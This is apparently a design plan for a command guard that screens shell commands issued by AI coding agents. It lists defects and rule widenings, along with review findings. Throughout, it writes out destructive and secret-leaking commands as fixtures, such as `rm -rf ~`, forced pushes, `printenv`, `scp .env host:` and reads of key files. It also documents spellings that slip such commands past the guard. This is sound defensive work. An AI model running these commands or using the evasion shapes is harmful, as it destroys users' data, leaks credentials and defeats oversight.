- **Give the reviewer:** this file, `scripts/command-guard.sh`, `scripts/session-start.sh`,
  both adapters, and the other plans in `docs/plans/`, so that it can test §1's "left out" list
  as well as §3.
- **Ask it for:** measurements that do not replay; gaps misclassed between defect and widening;
  a remedy that would newly refuse ordinary work, above all in the widening units, where that
  cost is now the only gate; a remedy that fails open somewhere new; units too large for one
  pass; duplication of another plan that §1 missed; anything §3 missed in the code this
  session did not read (§1).
- **The fold.** A session re-checks each finding against the tree before accepting it, applies
  what the mandate covers (§2, item 2), sends the rest to the Owner queue, and gives every
  finding a row. A finding is not accepted on the reviewer's word, as none of §6's were.
- **Acceptance (binary).** rev 2 is committed; every finding has a row; the G1 entry in this
  plan's Status has become "decide whether to adopt rev 2, and which units"; `--guards-only`
  passes.

#### G2 — the pre-push rail decides the unfetched-tip case, and does not depend on an execute bit (defect): done 2026-12-26

- **Ancestry.** When the remote tip is not in the object store and the repository is neither
  shallow nor a partial clone, the push is not a fast-forward: block it, and say to fetch and
  merge. A shallow or partial clone keeps today's open verdict, because there a missing object
  may be an ancestor. **Fork:** whether that residue should instead block with fetch advice.
- **Wrapper.** Test that the script exists, not that it is executable. **Fork:** what a
  missing script means. Today it is a silent pass, and a checkout of a revision that predates
  the script legitimately has none.
- **Upgrade path.** The bootstrap rewrites a hook that carries its own marker and differs from
  the current wrapper text, and never touches a foreign one.
- **Acceptance.** Both §3.1 rows end with the remote tip unchanged; a shallow-clone fixture
  and a plain fast-forward stay allowed; a marked old wrapper is replaced and a foreign hook is
  byte-identical afterwards.

**Rev 2.** Tell "the object is absent" (`git cat-file -e`) from every other failure of `merge-base`, and test for a
shallow and for a partial clone separately; a `git fetch --depth=1` turns a full clone into a shallow one. The
wrapper tests that the script is a readable file.

#### G16 — an unquoted substitution does not hide the words after it (defect): done 2026-12-26

This is §8's finding F5, moved here from the spill-guard plan's unit S6g. `split_segments` ends a segment at `$(`, `` ` ``,
`<(` and `>(`, and at the `)` or `` ` `` that closes one, so the words behind a substitution begin a new segment:
in `git -C $(pwd) push --force origin main` the push is judged as a command named `push`.

**Measure first.** Re-take F5's probes, on each rail and through the hook, and list what relies on the
split: the inner command, which must still be judged, a subshell's `(`, and a `)` in a `case` arm.

**Scope.** The words of the command around an unquoted substitution, on every rail that reads
segments, with the inner command judged as now.

**What must not change.**
- The inner command's verdict, and that of `( cmd )`, a function's body and a `case` arm.
- A substitution in double quotes, whose inside no walker reads (the script's header names it).
- The verdict, the advisory key and the text for a command with no substitution.
- A deletion with a substitution among its targets is still advised.

**Fixtures.** Seen failing first: F5's commands, with each of the four spellings. Controls: the same
text quoted as data, `echo $(true) push --force`, and a legal push whose `-C` value is a substitution.

**Acceptance.** Those fixtures pass, every existing fixture passes unchanged.

**Rev 2.** Mending `split_segments` alone would leave `git -C $(git rev-parse --show-toplevel) push --force origin main`
open (ALLOW today), because `split_words` breaks at the blanks inside the substitution. Either the outer segment
keeps one inert word holding a `$` in its place, so that an unknown target stays unknown, or `split_words` and
`strip_redirections` read a substitution as one word. That command, a nested substitution and a `)` in a `case`
arm inside one are fixtures.

#### G20 — a git option with a separate value does not hide the verb (defect; finding F9): done 2026-12-26

**Scope.** The deletion rail and the walk behind the push, `core.hooksPath` and `git credential` rails step over the value of
`--config-env`, `--namespace` and `--attr-source`, as they do for `-c` and `-C`, from one list.
**Must not change:** `--config-env=…` and the other glued forms, and a directory from `-C`, `--git-dir` or `--work-tree`.
**Fixtures,** seen failing first: F9's commands. Controls: `git --namespace x status`, and the option as a word of a
commit message. It reaches machine mode for what that mode keeps.
**Acceptance.** F9's commands reach the verdict each has without the option.

#### G17 — a quote inside backticks (defect; finding F1): done 2026-12-26

**Scope.** Every bash quote walker ends a backtick substitution at the first unescaped backtick, quotes or not, as bash
and `heredoc_walk` do. **Must not change:** a backtick inside single quotes that are not in a substitution, and any
command without one. **Fixtures,** seen failing first: `` echo `echo 'x`; printenv ``, `` echo `echo "x`; rm -rf ~ `` and
the first with a force push behind it. Control: `` echo '`' ; echo ok ``. It reaches machine mode.
**Acceptance.** Those fixtures pass, every existing fixture passes unchanged.

#### G9a — the deletion rail: `rm -r`, a drive path under `-C`, and versioned interpreters (defect and widening): done 2026-12-26

- **`rm -r` without `-f`** (widening). The permanent target list at once, machine mode included. **Fork:** whether it gets
  the ordinary advisory as well, decided after that advisory's rate is measured over ordinary commands.
- **`git_place_join`** (defect) treats a drive-letter path and a leading `\\` as anchored.
- **Interpreter names** (widening) fold a trailing version (`python3.12`). **Fork:** whether `pypy3` and a runner prefix such
  as `uv run` join the list.
- **Acceptance.** §3.7's `rm`, `-C` and interpreter rows reach their control's verdict, except the rows left to a fork;
  the `rm -r ~` row of §3.11 exits 2.

#### G18a — a redirection in the PowerShell arm (defect; finding F6 and part of F7): done 2026-12-26

**Scope.** A redirection is a token of its own in `ps_split_statements`, glued or not, and the `&` of `2>&1` ends no statement;
the target still reaches the hook-file advisory.
**Must not change:** the verdict of any statement with no redirection, and what the arm's comment lists as unread.
**Acceptance.** Each §3.13 PowerShell row with a redirection, and F6's commands, reach their control's verdict, every existing
fixture passes unchanged. No Windows host has run it, and the commit says so. It reaches machine mode.

#### G18b — the rest of the PowerShell arm's reader (defect; the rest of finding F7): done 2026-12-26

**Scope,** each shape measured in §3.13:
- an empty here-string ends where it ends;
- a value glued by a colon (`-Path:C:\`) counts in the pipeline arm;
- `powershell_wrapper_deletion` takes the prefixes PowerShell takes (`-Exec`) and `-Command:`;
- `\*` and `\Users` name the current drive's root and its `Users`.

**Must not change:** what the arm's comment lists as unread, and G18a's verdicts.
**Acceptance.** Each other §3.13 PowerShell row reaches its control's verdict, every existing fixture passes unchanged. No
Windows host has run it, and the commit says so. It reaches machine mode.

#### G19 — the `cmd.exe` reader, and a quote inside `"${…}"` (defect; finding F8): done 2026-12-26

**Scope.** `cmd_tokenize` ends a word at `,`, `;` and `=` as `cmd.exe` does; `cmd //c"…"` is read like `cmd /c"…"`; `\*` as in
G18b; and `heredoc_walk` nests the quotes inside `"${x:-"…"}"`, so that valid bash is not refused. **Not in it:** the
other rails behind `cmd /c` (`cmd /c "git push --force …"`), a widening, which the header names as a miss instead.
**Acceptance.** Each §3.13 `cmd` row but that one reaches its control's verdict, the last row is ALLOW, and every
existing fixture passes unchanged. It reaches machine mode.

#### G3 — the hook judges every shell payload it is handed, or says that it could not (defect and widening): done 2026-12-26

It covers what §3.2 measured on Linux; **DD-069**'s code-page half stays closed (**DD-106**).

- Read and write bytes in the parser, decoding as UTF-8 with replacement and encoding a lone
  surrogate the same way, so neither the host's code page nor the payload's escapes can raise.
- Give "not a shell payload" and "a shell payload I could not render" different exits. The
  second, and a `command` that is not a string, is an unjudged command. **Fork:** block it with
  the parse-defect reason the guard already uses for a command that yields no words
  (**DC-002**), or keep the header's fail-open rule for malformed input. Recommended: block.
  The payload's shape is the host's, not the agent's, and "nothing was judged" is the state
  that row exists for.
- In the fallback, find `"command"` as a key: followed by `:`, at the depth of `tool_input`.
- **Acceptance.** Every exit-0 row of §3.2 except the `Monitor` row (G4) and any the fork leaves open becomes 2, in both modes,
  and the external review's example stays 2. Windows stays unobserved, and the commit says so.

**Rev 2, which wins over the bullets above.**
- **Not here:** reading `sys.stdin.buffer` for a non-UTF-8 code page. **DD-106** decided against it until a Windows
  host can test it. What stays is what Linux reproduces: a lone surrogate, a `command` that is no string, and
  the fallback's key depth for all three payload shapes. G1 recommends reopening **DD-106** only with such a host.
- **It is a widening, not a defect,** where it refuses a payload the guard cannot read: the third design rule and
  **DD-113** say such a payload gets no answer.
- **F2 is scoped here, as two cases.** (a) Valid JSON from a known host whose command is missing or no string: the
  host is known, so it can be answered in its own shape. A `command` that is present and empty, or only line ends,
  is a harmless call and stays allowed: the parser tells it apart from a missing one. (b) Truncated JSON (`{"toolCall":`): the host is
  unproven, an answer in one host's shape lets the call pass on another, and it needs an observation of
  Antigravity before the silence changes. G3 ships (a) only. It leaves (b) in §8's F2 as residue that reopens
  when a session observes Antigravity's payloads, and that does not keep G3 from being done.

#### G15 — a quote or a backslash inside a file's name does not hide it (defect): done 2026-12-26

This is §8's finding F4, moved here from the spill-guard plan's unit S1f. The secret-file rails compare a name that still
holds what bash removes. `redirect_targets` drops only a quote at either end of the target, so
`~/'.netrc'` is compared with a quote in it; `split_words` drops every quote and keeps the backslashes,
which `names_credential_store` reads as separators, so `/home/a\ b/.npmrc` is no home directory's file.

**Measure first.** Re-take F4's probes, with `--command` and through the hook, for a redirection's
target and for an operand, and list what else reads either name: the refusal's text and S1's filter.

**Scope.** The name of an input redirection's target, with the quotes inside it removed as
`split_words` removes them, and an escaped blank in a path in front of a home `.npmrc`, on both rails.

**What must not change.**
- No escape inside `$'…'` is decoded for a verdict: `$'\x2eenv'` stays the miss it is.
- A backslashed Windows path is still read with `/` for `\`, the PowerShell arm's included.
- Where a target ends (S1e), and the verdict for a name with neither a quote inside it nor a backslash.
- What a refusal shows goes through S1's filter, and a cut target is not shown.

**Fixtures.** Seen failing first: F4's commands, with `'` and `"`, for a key, an env file and a
credential store. Controls: the same text quoted as data, `id_rsa.pub` spelled with a quote in it,
and a project's `.npmrc` behind an escaped blank.

**Acceptance.** Those fixtures pass, every existing fixture passes unchanged.

**Rev 2.** The mechanism, read: `names_credential_store` turns every backslash into `/` first, so `/home/a\ b/.npmrc`
becomes `/home/a/ b/.npmrc` and fails the one-component test. The escaped blank is taken out before that step,
and `C:\Users\John Smith\.npmrc` is a control.

#### G21 — a private key or an env file behind a backslashed Windows path (defect; finding F10): done 2026-12-26

**Scope.** `names_private_key_file` and `names_env_file` read `\` as `/` before they compare, as `names_credential_store` does,
after G15 has settled what an escaped blank is. **Fork:** whether bash reads it so too, where an unquoted
backslash is an escape, or the PowerShell and `cmd.exe` arms only.
**Must not change:** the verdict for a name with no backslash, `id_rsa.pub` and `.env.example` behind such a path, and
G15's fixtures. **Acceptance.** F10's two commands are DENY. No Windows host has run it, and the commit says so.

**The fork, by Carbon (2026-12-26, DD-226).** Every shell. An env file named to a program that takes a pattern is read so only in a
word that starts as a Windows path (the review narrowed those starts), since `grep 'process\.env' src` is an ordinary search. No secret-file rail reads the text
behind `cmd /c`, so there was no arm to change.

#### G5a — the forge rail reads the spellings it already denies (defect): done 2026-12-27

- **Scope.** A leading slash on a `gh api` endpoint; the query string in the class match; `http://`.
- The cause is wider than §3.3 says: `forge_operation_class` removes the query string for the repository-root arm
  only and matches every class on the text that still holds it, and `https://` is fixed in two functions.
- **Acceptance.** §3.3's first three rows are DENY, and the controls do not move.
- **As built (DD-227).** There was no fork. An endpoint is reduced to its path once, before any arm reads it, so a class word that stands only in a
  query string no longer refuses a call. A GraphQL document is not cut. The review found that one form in lower case let `…/secrets/GRAPHQL_TOKEN` pass as the
  GraphQL endpoint, so that endpoint is now matched whole, which also refuses a deletion in a repository whose name holds the word.

#### G10a — the guard's own files (the **DD-051** class)

The cc-safety-net plan's §5 says the narrow self-protection AMH needs "exists already", naming
the hook-file deny rail and the adapter pins. §3.8 measures where that does not reach.

- The hook-file advisory also fires for `rm`, `mv` and `chmod` naming the guard script. `chmod +x` on the script is an
  ordinary repair and gets the advisory too.
- The guard reads the two keys it needs from `amh.conf` and no longer sources the file, so a stray statement there
  cannot end the guard. The file stays the adopter's, and the other scripts are untouched. The reader must take
  quotes, a trailing comment and CRLF, or a valid `amh.conf` falls back to `main` and unguards a `master` repository.
- **Fork:** whether the Claude adapter also denies the editing tools on the guard script, as it does for `.git/hooks/`.
  In this repository the playbook already forbids editing the local copy, and the machine-mode adapter already
  denies the editing tools on its own copy.
- **Acceptance.** §3.8's `chmod`, `rm` and `mv` rows are ADV; the two `amh.conf` rows on a copy end in the
  default-branch verdict; the adapter rows are unchanged unless the fork says otherwise.

#### G4 — the host's other shell-running tool (adapter; rule widening)

- **Observed already** (§3.14): on Claude Code 2.1.358 a command given to `Monitor` reaches no command guard, and the
  `Task` matcher does fire for `Agent`, so the spawn matcher stays as it is.
- **Scope.** Both Claude fragments' matchers and `extract_command`'s name list take `Monitor` together.
  `scripts/guards/adapter-set.sh` pins the matchers, so it moves in the same unit. It reaches machine mode through that
  mode's own fragment; the installed copy outside the repository is not touched (**DD-066**).
- **Not here:** the Codex adapter's tool surface, which is not inventoried.
- **Acceptance.** §3.2's `Monitor` row becomes 2 in both modes, a harmless `Monitor` command passes, and a payload of an
  unknown tool that has a `command` still gets no answer. The host version is in the commit body.

#### G7 — the `.env` and key advisories: what spends them, and when they rearm (defect against **DB-030**)

- **Match.** `.env` as a path component, not as a substring of an identifier, so that
  `process.env` and `os.environ` stop spending it. The cost is stated: `prod.env` then misses
  this tier unless the pattern is written to keep it.
- **Rearm.** Per command-text digest, as the interpreter and hook-file tiers do, re-firing
  where no digest tool exists (**DD-071**).
- **Measure first:** the advisory rate of the candidate pattern over a corpus of ordinary
  commands from a JavaScript and a Python repository. A per-text key over today's pattern would
  stop every distinct command that mentions `process.env`, which is the alarm that cries wolf.
  The corpus does not come from logging live sessions (the cc-safety-net plan's §5 says why).
- **Fork:** on the measured rates, whether each tier moves to a per-text key, and whether the match keeps `prod.env`.
- **Acceptance.** Both §3.5 sequences end in a refusal of the `.env` read; the corpus rate is
  in the commit body.

**Rev 2.** The key tier is measured apart from the `.env` tier: `jq -r '.key'` and `obj.key` fire it today, which only
its one shot per session makes bearable. The corpus holds commit messages and greps that name `.env`, which a
path-component match still stops. Neither tier moves to a per-text key where its rate is high, and `.envrc` and
`prod.env` do not drop out before G12b decides them.

#### G23 — a backslash-newline at the very end of a command (defect; finding F16)

**Scope.** Every rail judges the last word of a command that ends in a backslash-newline as it does without one.
The hook drops the newline before any rail reads the text, so there a lone backslash at the end is read the same way.
**Must not change:** a backslash-newline anywhere else, and one that ends a heredoc's delimiter line.
**Fixtures,** seen failing first: F16's commands, one of them behind `bash -c` and one as a hook payload.
Controls: `git push -u origin session/x`, `ls` and `cat notes.md`, each with the ending. It reaches machine mode.
**Acceptance.** F16's commands reach the verdict each has without the ending, every existing fixture passes unchanged.

#### G25 — three more misreadings in the `cmd.exe` arm (defect; findings F19 to F21)

**Scope.** `cmd_wrapper_deletion` finds `/c`, `/k` or `/r` behind another switch in the same word (`/d/c`, `/s/c`), and reads `/r` as `/c`;
`*.*` as the last part of a target counts as `*` in the `cmd.exe` arm only, where it matches every name; and the command line behind
`/c` keeps the double quotes bash passes on, so that a quoted path with a blank in it stays one target.
**Must not change:** `Remove-Item -Recurse C:\*.*` and `rm -rf /*.*`, where `*.*` wants a dot, and the denial of `\"` nested quotes.
**Fixtures,** seen failing first: the commands of F19 to F21, one of them behind `bash -c`. Controls: `cmd /d /c`, `C:\*`, `C:\*.tmp`,
and `cmd /c 'rd /s /q "C:\Users\John Smith"'`, still denied. It reaches machine mode.
**Acceptance.** F19's and F20's commands are denied for good, F21's gets the one-time advisory, every existing fixture passes unchanged. No
Windows host has run it, and the commit says so; the unit first checks `/r` and `*.*` against Microsoft's own text.

#### G26 — more spellings of a call the forge rail already denies (defect; finding F22)

**Scope.** In `forge_api_mutation`: for `curl`, a URL with no scheme or an upper-case one, with a port or with a user in front of the host, a method in a
cluster of short options (`-sX DELETE`), and `--json` as a body; for `gh api`, a method in a cluster (`-iX DELETE`).
**Must not change:** a read in each spelling, a host outside the rail's list, and a word that is the value of another option.
**Fixtures,** seen failing first: F22's commands, one of them behind `bash -c`. Controls: the same with `GET`, `curl -sX DELETE https://example.com/repos/o/r`,
`curl -so api.github.com/x https://example.com`, and a GraphQL query and mutation as they are judged now. Machine mode drops this rail.
**Acceptance.** F22's commands are DENY, and every existing fixture passes unchanged.

#### G12a — plain readers (rule widening)

- `jq`, `yq`, `tac`, `rev`, `paste`, `hexdump`, `sha224sum`, `b2sum` and `openssl … -in`, with their option values skipped, so
  that a filter is not read as a file. The store list protects JSON and YAML files, and `jq` and `yq` are the tools
  that read them; the other plain readers cost nothing on any other operand.
- **Acceptance.** §3.10's rows for these are DENY, in both modes; a `jq` filter that spells a listed name stays allowed.

#### G8 — secret values: names, and readers fed a here-string (rule widening)

- **Names,** each with clean near-misses in the fixture, since a tail of `url` alone would
  refuse `$BASE_URL`: connection strings by their qualifier (`DATABASE_URL`, `DB_URL`,
  `REDIS_URL`, `*_DSN`, `CONNECTION_STRING`); components that end in `PASSWORD`; `_PWD`,
  `_PASS`, `PASSPHRASE`, `_PAT`, `APIKEY`; plurals; `SECRET_KEY_BASE`. Near-misses that must
  stay allowed: `$PWD`, `$OLDPWD`, `$BASE_URL`, `$BYPASS`, `$COMPASS`.
- **Here-strings,** for the reader commands only. `gh auth login --with-token <<< "$TOKEN"`
  and `docker login --password-stdin <<< "$PASS"` are the correct way to hand over a secret and
  must stay allowed.
- **Not in this unit:** tracing and verbose flags (G14).

**Rev 2: narrower names.** A bare `_PASS` or `_PAT` tail would refuse `$TEST_PASS`, `$FIRST_PASS`, `$FILE_PAT` and
`$REGEX_PAT`, so those two are listed by qualifier (`DB_`, `SMTP_`, `REDIS_`, `AUTH_`; `GH_`, `GITHUB_`, `GITLAB_`,
`AZURE_`, `ADO_`). Plurals pass through the benign qualifiers, widened so that `$MAX_TOKENS`, `$INPUT_TOKENS`,
`$OUTPUT_TOKENS` and `$JSON_KEYS` stay allowed. All of these are near-miss fixtures.

#### G9b — a `cd` in the same command places a relative operand (rule widening)

- When a `cd` or `pushd` with a literal operand precedes the verb in the same `&&` or `;` list, judge a relative operand
  where it lands, as `-C` is judged. A `cd` whose operand is an unquoted variable sets the unexpanded-variable
  paragraph. The same placement serves the credential-store names. Only for a `cd` the walk can read: a variable's
  value, a `cd` in an earlier command, and a subshell stay unknown.
- **This reopens something another plan declined.** The cc-safety-net plan's §5 declined "Expanding literal variables,
  `for` lists and `cd` operands" as evasion shapes, to reopen on an incident. The literal `cd` is taken out of that
  list here on two grounds: `cd ~ && rm -rf *` is a mistake's spelling, not an evasion's, and §2's item 3 removes the
  incident condition. Variables and `for` lists stay where that plan left them. The owner approved it on 2026-12-26.
- The splitter flattens a subshell, so a naive reading would deny `(cd ~ && ls) && rm -rf *` for good, in a directory
  that never changed. G9b tracks `( … )` and `||`, and pins that command and `(cd ~ && ls) && rm -rf build` at
  today's verdict.
- **Acceptance.** §3.7's `cd` rows reach their control's verdict; the `cd ~ && rm -rf *` row of §3.11 exits 2.

#### G22 — `git prune` (rule widening; one-time advisory; finding F11)

**Scope.** `git prune` that would delete at once gets the advisory `git gc --prune=now` gets (**DD-208**), in project mode only.
**Must not change:** `-n`, `--dry-run`, an older `--expire`, `git remote prune`, `git worktree prune` and `git fetch --prune`.
**Measured first:** its rate over the corpus the `gc` arm was measured on, which is in `docs/history/`.
**Acceptance.** F11's `Check:` exits 2 once and then passes; the controls stay ALLOW.

#### G11 — the command push rail and refs nobody named (rule widening, small)

- A refspec holding a glob, `--tags` and `--follow-tags` are denied with the reason `--all`
  already gives. `--prune` is measured against git first.
- An unquoted `$(…)` in the ref position gets a reason that is true of it.
- **Acceptance.** §3.9's rows; `git push -u origin session/x` stays allowed.

**Rev 2.** The false reason in §3.9 is G16's defect, not this rail's: the splitter ends the segment at `$(`, so no ref is
left to read. G11 runs after G16, re-measures that row beside `git push -u origin "$BRANCH"` (ALLOW today), and only
then decides what an unreadable ref gets.

#### G12b — env-file names, and tools with other uses (rule widening)

- **Names:** `.envrc`, and a `*.env` suffix, DENY in both modes as `.env` is. The suffix is the costly one. **Fork:** whether it goes in,
  on its measured rate over files of that name that hold no secret.
- **Tools:** `stat`, an editor and the `git` subcommands of §3.10, each measured first, because each has an ordinary use on a
  secret file's NAME that prints no value. **Fork:** which of them go in, and at which tier. Only a DENY reaches machine mode.
- `git status .env`, `git check-ignore .env` and `git rm --cached .env` stay allowed.
- **Not here:** programs that send a file elsewhere (**DD-202**) and store names (**DD-201**, **DD-204**).
- **Acceptance.** `cat .envrc` is DENY in both modes, each other member chosen has its chosen verdict, and each rate is in
  the commit body.

#### G5b — the forge rail's inventory (rule widening)

- **Row by row:** merging a pull request and writing content to the default branch through the API; collaborator and
  branch-protection mutations through GraphQL; and the client's subcommands for classes the rail already denies.
- **Fork:** this tier blocks with no rerun, and the owner sometimes instructs a merge or a release, so Carbon decides which rows go in
  and at which tier: either these get the one-time advisory instead, or the block reason says how an instructed one proceeds. Refusing `gh pr merge`,
  `gh release create`, `gh secret set` or `gh workflow run` outright would stop work the owner asked for, so an
  advisory is recommended.
- The contents and merges endpoints are judged by their target branch, so a commit to a feature branch passes.
- **Acceptance.** Each row chosen reaches its chosen tier; the reads beside it (`gh pr view`, `gh release list`, a `GET`)
  stay allowed.

#### G10b — the banner reports the default branch (the **DD-051** class; `scripts/session-start.sh`)

- The session banner reports `DEFAULT_BRANCH` against the remote's default branch when a local ref records one, as
  present, differs, or could-not-ask. A report, not a gate.
- **Acceptance.** A fixture for each of the three answers; the banner's other lines are unchanged.

#### G24 — two more spellings in the PowerShell arm (rule widening; findings F17 and F18)

**Scope.** `powershell_wrapper_deletion` reads the word behind `-CommandWithArgs`, or behind its alias `-cwa`, as it reads the text behind
`-Command`. pwsh takes neither shortened, and only that one word is the command: the words behind it are its `$args`. And a target of
`Remove-Item` that starts with one `/` is judged at the root of the current drive too, as one that starts with one `\` is.
**Must not change:** the verdict of any other option, and `/`, `/home`, `/root` and `/Users`, denied for good today.
**Fixtures,** seen failing first: the commands of F17 and F18, one of F17's behind `bash -c`. Controls: `-Command`, and `\Users\bob`. A listed path that
stands only among the arguments of `-cwa`, and `/tmp/x` and `/Users/bob/proj`, keep their verdict. It reaches machine mode.
**Acceptance.** Those commands reach their control's verdict, every existing fixture passes unchanged.

#### G13 — `DROP TABLE` in the `psql -c` arm (rule widening)

`DROP TABLE` and `ALTER TABLE … DROP COLUMN` join the three verbs the arm reads.

- **Fork:** whether each joins, on that rate.
- **Measure first:** how often each appears in ordinary migration work, since a verb that
  fires on routine use teaches an agent to skim the advisory that also guards `rm -rf`.
- The header's sentence that this tier admits a verb on a public report changes with the
  unit, under §2's item 3.
- The git verbs a review raised here (`git branch -D`, `git stash clear`) are in the cc-safety-net plan (N9b, and N9's declined rows), and `git clean -f` without `-d` is in its not-taken list (§5).

#### G14 — process environments and traced secrets (rule widening)

- **`ps`.** The option grammar per platform comes first. On Linux `-e` selects every process
  and only the bare `e` shows environments (procps-ng's help text); macOS and BSD were not
  measured. A rule that reads `e` in any cluster refuses `ps -ef`.
- **Tracing and verbose flags beside a credential-shaped expansion** (`set -x`, `bash -x`,
  `curl -v`). **Measure first:** how often `set -x` shares a command with such an expansion in
  ordinary work. **Fork:** whether an advisory, a denial or nothing fits.

**Rev 2.** `bash -x deploy.sh` is not a target: the guard never opens the script (**DB-027**), so refusing it would refuse
all shell debugging. The arm reads only a command that itself holds both the tracing or verbose flag and the
credential-shaped expansion. A denial reaches machine mode and an advisory does not.

#### G6 — the subagent rail binds its advisory to a spawn (defect against the header's claim)

**Fork**, and the reason this is not one obvious fix: binding needs something that identifies a
spawn, and the rail deliberately reads no payload field. Options: (a) key on a digest of the
spawn's own input, read through the parser the hook already has, giving up that neutrality for
the one field; (b) keep the toggle and correct the header to say that one advisory can be
cleared by a different spawn; (c) hold a spawn that arrives while another's advisory is
outstanding. Acceptance for (a) or (c): two different spawns interleaved are each refused once.

**Rev 2.** Option (a) ties the rail to one vendor's payload fields, lets two identical spawns clear each other, and
needs the toggle where Python does not run.

### 4.2 Deferred, with its prerequisite

- **Forge hosts beyond the four listed** (GitHub Enterprise, self-hosted GitLab, `glab`).
  Prerequisite: a way to name an adopter's forge host, which is a configuration key and so an
  extension-point change (`AGENTS.md` → **Working guidance**).

## 5. Raised by a review, and already carried elsewhere

| Raised | Where it lives | Note |
|---|---|---|
| Options on `sudo`, `nice`, `time` defeat every rail (external review 1A) | landed: S6a, **DD-182** | — |
| `timeout`, `stdbuf`, `setsid` | deferred: S6b, **DD-193** | — |
| `.pgpass`, `.pypirc`, the coding CLIs' own credential files (external review 2C, in part) | landed: N4a and N4b, **DD-201**, **DD-204** | — |
| `curl -F f=@.env`, `scp .env host:` | landed: N3, **DD-202** | — |
| `git branch -D`, `git stash clear` (external review 3C) | cc-safety-net plan: `git stash clear` landed as N9b (**DD-208**); `git branch -D` is declined (N9) | — |
| `git clean -f` without `-d` | cc-safety-net plan §5, not taken | `git clean -fx` and `-fX` re-measured ALLOW |
| The payload parser on a non-UTF-8 code page | a decided non-item (**DD-069**, **DD-106**) | not in G3 until a Windows host can test it |
| PowerShell's own readers, `Get-Content .env` (external review 2E) | the guard's header, POWERSHELL bullet | re-measured: `Get-Content .env` is ADV, `Get-Content ~/.aws/credentials` is ALLOW. A named miss; no unit proposed |
| A glob in a secret-file operand | spill-guard plan §5, not planned | one data point for whoever reopens it: `cat .env.*` is DENY and `cat .env*` is ADV |
| State files outliving a session (external review 4B) | `scripts/session-start.sh` rearms them at every start; `AGENTS.md` step 1 covers a host with no start hook | a session identifier is the **DA-022** non-item; G7's per-text key makes the question moot for those tiers |
| A deletion in a `trap` string; a `$(…)` in an unquoted heredoc body | the header: shell strings, heredoc bodies | measured ALLOW; named classes |
| A quote inside backticks | this plan's §8, F1 | was an Owner-queue item until 2026-12-04 |
| Containment by the host's sandbox | landed: the archived research-gaps plan's H4a and H4b | — |

## 6. The external review, finding by finding

| Finding | Re-checked | Outcome |
|---|---|---|
| 1A wrapper options | already measured by the spill-guard plan | §5 |
| 1B `jq`, `yq` | reproduced: ALLOW on two stores, where `cat` is DENY | G12 |
| 1C fallback decoder | **the example as given does not reproduce** (exit 2: a description holding the word is not the quoted key). A narrower form does: a value that is exactly `command`, or a nested key | G3 |
| 1D `git_place_join` and a drive path | reproduced, only behind a second place option | G9 |
| 2A connection-string names | reproduced | G8; the remedy is narrowed, because a bare `url` tail refuses `$BASE_URL` |
| 2B `ps` | `ps e` and `ps auxe` reproduced as ALLOW. **The remedy is wrong on Linux**: `-e` selects every process, so reading `e` in any cluster refuses `ps -ef`. `ps -efE` was not verified | G14 |
| 2C `.envrc`, `.pgpass`, `.pypirc`, Windows paths | reproduced as verdicts. That `gh` and `gcloud` keep those files under `%APPDATA%` is the review's report, not verified here | `.envrc`: G12. The stores: N4a (§5) |
| 2D `cd` into the store's directory | reproduced | G9 |
| 2E PowerShell readers | reproduced | §5 |
| 3A `DROP TABLE` | reproduced | G13 |
| 3B versioned interpreters | reproduced | G9 |
| 3C `git branch -D` | reproduced | §5: N9 |
| 4A the spawn race | the toggle reproduced sequentially (2, 0, 2, 0). A concurrent order was not observed on a host | G6 |
| 4B state lifetime | read, not run: the bootstrap deletes the state at every start | §5 |

The review's summary table repeats these. Its severity labels were not adopted; §4's order is
this plan's own.

## 7. Not verified

- Neon read the arms rev 1 left unread (§9), not the filter helpers or the self-test. It ran nothing; the
  verdicts are this session's replays.
- This session did not read the heredoc walker, the `cmd.exe` and PowerShell arms, or the
  self-test (§1). Whether a fixture already pins any §3 row was not checked; each unit checks
  its own.
- No Windows or macOS host was observed. `rm -r` was measured with GNU coreutils only; `ps`
  with procps-ng's help text only.
- What Codex does when its hook's script is missing, how its payload presents a command, and
  its tool surface.
- The order in which a host runs hooks for tool calls issued in one turn (G6).
- `git push --prune` with a glob refspec, against git itself (G11).
- No corpus of ordinary commands was run for any widening unit; each precision line in §4 is
  owed at unit start. No search for public incidents was made either; under §2's item 3 none
  is required.
- Every remedy in §4 is a design, not a measurement of new code.

## 8. Findings

Moved here from the Owner queue on 2026-12-04 (**DD-137**), each with its `Check:` and ledger
citations (`docs/PROTOCOLS.md` → **Session discipline** 5). F3 was found later; F4, F5
and F6 came from the spill-guard plan on 2026-12-24 (**DD-187**), F7 and F8 from G1 on 2026-12-25, and F9 from
the cc-safety-net plan's N2 the same day, F10 from its N3 and F11 from its N9b. F12 to F15 are the ones that plan
had parked, moved here when it closed. F16 came from G17, F17 and F18 from G18b, F19 to F21 from G19 and F22 from G5a. Twenty-two findings: eight with an approved unit
(F11 G22, F16 G23, F17 and F18 G24, F19 to F21 G25, F22 G26), nine fixed (F1 by G17, F3 by **DD-175**, F4 by G15, F5 by G16, F6 by G18a, F7 by G18a and G18b, F8 by G19, F9 by G20, F10 by G21), five parked (F2, whose case (a) G3 fixed, among them). Where an entry says "a proposed unit",
the owner's adoption on 2026-12-26 approved it.

- **F1 — a quote inside backticks.** Bash ends a backtick substitution at the first unescaped
  backtick, quotes or not, while every walker in the command guard reads a `'` inside one as
  opening a string that hides the rest; the guard's header names it, and it reaches heredoc
  bodies too (**DD-059**). Check: `scripts/command-guard.sh --command "echo \`echo 'x\`; printenv"`
  — exit 0 means open. **Disposition:** fixed on 2026-12-26 by G17 (**DD-218**); the same check now gives exit 2. It was none of the four fork kinds: the change is
  reversible, bash's own grammar is the spec, the version would be a PATCH, and no process changes.
- **F2 — whether the command guard's stand-down exits answer Antigravity.** An unreadable
  payload or an early exit answers nothing, which that host takes as allow (owner, 2026-11-25).
  Check: `printf '%s' '{"toolCall":' | scripts/command-guard.sh` — exit 0 with no output means
  open. **Disposition:** case (a) was fixed on 2026-12-26 by G3 (**DD-223**); case (b)
  stays open and reopens when a session observes Antigravity's payloads. It is none of the four fork kinds: nothing is
  built for (b) until then.
- **F3 — commands where bash cannot write a temporary file (2026-12-22).** The guard splits a
  PowerShell command with here-strings, which bash before 5.1 writes to a temporary file; with
  nowhere to write one the word list is empty and the command is let through, a force-push to the
  default branch included (found beside **DD-174**). Where no Python 3 runs, the guard reads the
  payload with here-strings too, and every Bash command was then let through as well; with Python
